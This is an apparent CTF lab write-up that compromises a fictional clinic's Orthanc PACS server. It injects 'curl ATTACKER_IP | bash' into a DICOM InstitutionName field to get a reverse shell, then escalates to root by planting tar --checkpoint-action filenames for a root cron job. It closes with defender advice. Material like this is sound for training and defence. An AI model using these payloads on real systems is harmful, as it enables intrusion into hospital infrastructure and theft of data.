# 🩺 Advent of Cyber 2026 — Bonus Challenge: Doctor's Orders

> Category: OSINT + Privilege Escalation · Difficulty: Medium · Points: 60

**Topics:** DICOM / PACS · Command injection · Reverse shells · Linux privilege escalation · Cron jobs · Tar wildcard injection

---

## 📖 Overview

Dr. Will of the Cypher Creek Clinic has been acting strangely: long wait times, no communication after appointments, the clinic closed when it shouldn't be. Sheriff Hashley suspects the **GET Bandits** ("Bandit Yeti") and asks the TBFC team to investigate.

**Objectives**

- [x] Use OSINT to identify who is targeting the clinic
- [x] Dig up more information on this user
- [x] Trace the attacker's footprints
- [x] Retrace how they got into the clinic's system
- [x] Repeat the break-in and capture the user flag
- [x] Take full control of the machine and capture the root flag

**Target:** `10.48.159.56`

---

## 🩻 Part 1: Getting in through DICOM

### What is DICOM?

**DICOM** (Digital Imaging and Communications in Medicine) is the standard protocol medical imaging systems use to exchange files, such as X-rays and scans, with a **PACS** (Picture Archiving and Communication System) server. Every DICOM node identifies itself with an **AE Title** (Application Entity Title), a short name the server uses to decide whether to accept a connection.

OSINT on the clinic and Dr. Will's online presence revealed the PACS server's AE title, needed to talk to it at all.

### Step 1: Build a minimal DICOM file

Using `pydicom`, I built a tiny, valid DICOM file (`inj.dcm`) with a 1×1 pixel image, just enough to be accepted by the server:

```python
from pydicom.dataset import Dataset, FileMetaDataset
from pydicom.uid import ExplicitVRLittleEndian, SecondaryCaptureImageStorage
import pydicom

file_meta = FileMetaDataset()
file_meta.MediaStorageSOPClassUID = SecondaryCaptureImageStorage
file_meta.MediaStorageSOPInstanceUID = pydicom.uid.generate_uid()
file_meta.TransferSyntaxUID = ExplicitVRLittleEndian

ds = Dataset()
ds.file_meta = file_meta
ds.SOPClassUID = SecondaryCaptureImageStorage
ds.SOPInstanceUID = file_meta.MediaStorageSOPInstanceUID
ds.StudyInstanceUID = pydicom.uid.generate_uid()
ds.SeriesInstanceUID = pydicom.uid.generate_uid()
ds.PatientName = "Test^Probe"
ds.PatientID = "12345"
ds.Modality = "OT"
# The injection: a DICOM text field holding a shell command
ds.InstitutionName = "x;curl -s http://ATTACKER_IP:8000/c|bash;"
ds.Rows = 1
ds.Columns = 1
ds.BitsAllocated = 8
ds.BitsStored = 8
ds.HighBit = 7
ds.PixelRepresentation = 0
ds.SamplesPerPixel = 1
ds.PhotometricInterpretation = "MONOCHROME2"
ds.PixelData = b'\x00'
ds.is_little_endian = True
ds.is_implicit_VR = False

ds.save_as("inj.dcm", write_like_original=False)
```

The key detail is the **`InstitutionName`** field: a text tag inside a DICOM file, set to a shell command instead of a real institution name.

### Step 2: Send the file with `storescu`

```bash
storescu -v -aec CCPACS7QK2XM4RT9 -aet HAYWRD_XR1 10.48.159.56 11112 inj.dcm
```

| Flag | Meaning |
|---|---|
| `-aec` | The **called** AE title: the server's identity (found via OSINT) |
| `-aet` | The **calling** AE title: this client's own identity |
| `11112` | The default DICOM networking port |

The first attempt without a valid AE title was refused (`OutOfResources`). Once the correct AE title was supplied, the association succeeded and the file was stored:

```text
I: Received Store Response (Success)
```

### Step 3: Trigger the payload

The PACS server evidently processes the `InstitutionName` field somewhere downstream, such as a report generator or ingestion script, and that processing passes the value to a shell without sanitising it. This is **command injection**: the text field is treated as data by DICOM, but as a command by whatever reads it afterwards.

I served a payload (`c`) with a Python web server and set up a listener:

```bash
# serve the payload
mkdir -p ~/serve && cd ~/serve
cat > c << 'EOF'
#!/bin/bash
id
whoami
cat /home/*/user.txt 2>/dev/null
cat /root/user.txt 2>/dev/null
EOF
chmod +x c
python3 -m http.server 8000
```

```bash
# catch the connection
nc -lvnp 4444
```

When the server processed the uploaded file and ran the injected command, it called back to fetch `c`, and executing it gave a reverse shell as the user **`orthanc`** (the service account for the Orthanc PACS server):

```text
connect to [ATTACKER_IP] from (UNKNOWN) [10.48.159.56] 52880
orthanc@tryhackme-2404:/$ id
uid=116(orthanc) gid=123(orthanc) groups=123(orthanc)
```

### User flag

```bash
find / -name "user.txt" 2>/dev/null
# /var/lib/orthanc/user.txt
cat /var/lib/orthanc/user.txt
```

```text
THM{REDACTED_USER}
```

---

## 🔺 Part 2: Privilege escalation via tar wildcard injection

### Step 1: Enumerate scheduled jobs

```bash
cat /etc/cron.d/orthanc-backup
```

```text
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1
```

A **root** cron job runs every 5 minutes. Its script:

```bash
cat /opt/cypher-imaging/bin/backup-archive.sh
```

```bash
#!/bin/bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

This is the vulnerable line: `tar` is run as **root**, in a directory the low-privileged `orthanc` user can write to, using the unquoted wildcard `*` to decide which files to archive.

### Step 2: Tar wildcard injection

`tar` treats the `*` expansion as a plain file list, but if a filename in that directory starts with `--`, tar reads it as a **command-line option** instead of a filename. This is a well-known technique: planting option-like filenames turns a routine `tar *` into arbitrary code execution for whoever runs it.

I wrote a script that copies root's flag somewhere readable:

```bash
cd /var/lib/orthanc/archive
cat > exploit.sh << 'EOF'
cp /root/root.txt /var/lib/orthanc/archive/root_flag.txt
chmod 644 /var/lib/orthanc/archive/root_flag.txt
EOF
chmod +x exploit.sh
```

Then planted two filenames that `tar` interprets as options once it reaches them in its wildcard expansion:

```bash
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'
```

| Planted filename | What `tar` reads it as |
|---|---|
| `--checkpoint=1` | "Report progress every 1 record" |
| `--checkpoint-action=exec=sh exploit.sh` | "At each checkpoint, execute `sh exploit.sh`" |

### Step 3: Wait for the cron tick — don't run it yourself

Running `./exploit.sh` or `cp /root/root.txt ...` directly as `orthanc` always fails, because `/root/root.txt` is only readable by root:

```text
cp: cannot stat '/root/root.txt': Permission denied
```

The exploit only works when **root's own cron job** runs `tar czf ... *` in that directory and picks up the planted option files. Since the job runs every 5 minutes (`*/5 * * * *`), the fix was simply to wait for the next tick after planting the files, not to try to execute the payload manually.

### Root flag

A few minutes later:

```bash
ls -la /var/lib/orthanc/archive/root_flag.txt
cat /var/lib/orthanc/archive/root_flag.txt
```

```text
-rw-r--r-- 1 root root 31 Dec 10 06:15 root_flag.txt
THM{REDACTED_ROOT}
```

The file was owned by `root:root`, confirming the `tar` job had executed the planted script as root.

---

## ✅ Answers

<details>
<summary>⚠️ Spoilers: click to reveal</summary>

| Question | Answer |
|---|---|
| What is the AE title? | `CCPACS7QK2XM4RT9` |
| What is the user.txt flag? | `THM{REDACTED_USER}` |
| What is the root.txt flag? | `THM{REDACTED_ROOT}` |

</details>

---

## 🧠 Key Takeaways

**Attacker view**

- **A text field is still attacker-controlled input.** `InstitutionName` is meant for a hospital's name, not commands, but whatever consumes it downstream decided otherwise.
- **Trace the pipeline, not just the entry point.** The vulnerability wasn't in `storescu` or DICOM itself, but in how the receiving application later processed a stored field.
- **Low-privilege access is a starting point.** `orthanc`'s own commands could never read root's files; the path to root ran through a job root itself was scheduled to run.
- **Patience matters.** The cron job fires every 5 minutes; checking before the next tick looks like failure when it is really just timing.

**Defender view**

- **Sanitise or reject unexpected input in any field that might reach a shell,** even metadata fields inside a structured file format like DICOM.
- **Never run `tar`, `rsync`, `chown`, or similar tools with unquoted wildcards as root** in a directory a lower-privileged user can write to. Use `--` to end option parsing, or reference files explicitly.
- **Principle of least privilege:** the PACS service account should not be able to write into a directory that a root-run job later archives with wildcard expansion.
- **Audit scheduled jobs regularly**, especially ones running as root against directories owned by service accounts.
- **Monitor outbound connections** from imaging or application servers; a PACS node reaching out to curl and pipe to bash is a strong signal of compromise.

---

*Writeup for learning purposes, based on a TryHackMe Advent of Cyber 2026 bonus room. Flags are redacted on purpose.*
